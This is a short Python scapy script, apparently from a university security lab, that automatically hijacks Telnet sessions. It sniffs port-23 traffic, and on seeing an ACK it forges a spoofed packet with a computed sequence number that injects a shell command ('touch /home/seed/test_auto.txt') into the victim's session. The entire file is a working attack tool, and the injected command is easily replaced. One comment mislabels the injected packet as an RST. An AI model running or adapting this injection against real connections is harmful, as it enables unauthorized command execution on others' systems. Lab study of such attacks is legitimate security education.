# Automatic TCP SESSION HIJACK
# Jettapol Tuetrakul
# jt5326@nyu.edu
from scapy.all import *

def hijack_packet(pkt):
        sniffed_ip = pkt[IP]                                                                               #Get Sniffed IP
        sniffed_tcp = pkt[TCP]                                                                             #Get Sniffed TCP
        # print packet details
        print(f"src ip: {sniffed_ip.src}")
        print(f"src dst: {sniffed_ip.dst}")
        print(f"src port: {sniffed_tcp.sport}")
        print(f"dest port: {sniffed_tcp.dport}")
        print(f"seq: {sniffed_tcp.seq}")
        print(f"ack: {sniffed_tcp.ack}")
        print(f"flags: {sniffed_tcp.flags}")
        print(f"payload: {sniffed_tcp.payload}")

        # Looking for the last TCP packet
        if sniffed_tcp.dport == 23 and sniffed_tcp.flags == "A":                                            #Found a Telnet Connection
                print("==>hijacking session")
                #construct a packet and launch TCP session Hijack
                ip = IP(src=sniffed_ip.src, dst=sniffed_ip.dst)                                             #Constructing IP
                new_seq = sniffed_tcp.seq + len(sniffed_tcp.payload)                                        #Calculate new SEQ number
                tcp = TCP(sport=sniffed_tcp.sport, dport=23, flags="A", seq=new_seq, ack=sniffed_tcp.ack)   #Constructing TCP
                data = "\n touch /home/seed/test_auto.txt\n"
                new_pkt = ip/tcp/data                                                                       #Constructing a packet
                send(new_pkt, verbose=0)                                                                    #Send RST packet
                print("==>session hijack!!: add txt file on target machine")
                exit(0)

        print("========================================")

f = "tcp port 23"                                                                                       #FILTER TCP 23 packet
sniff(iface="br-3cc6746ed899", filter=f, prn=hijack_packet)                                             #Sniff packet from assigned interface
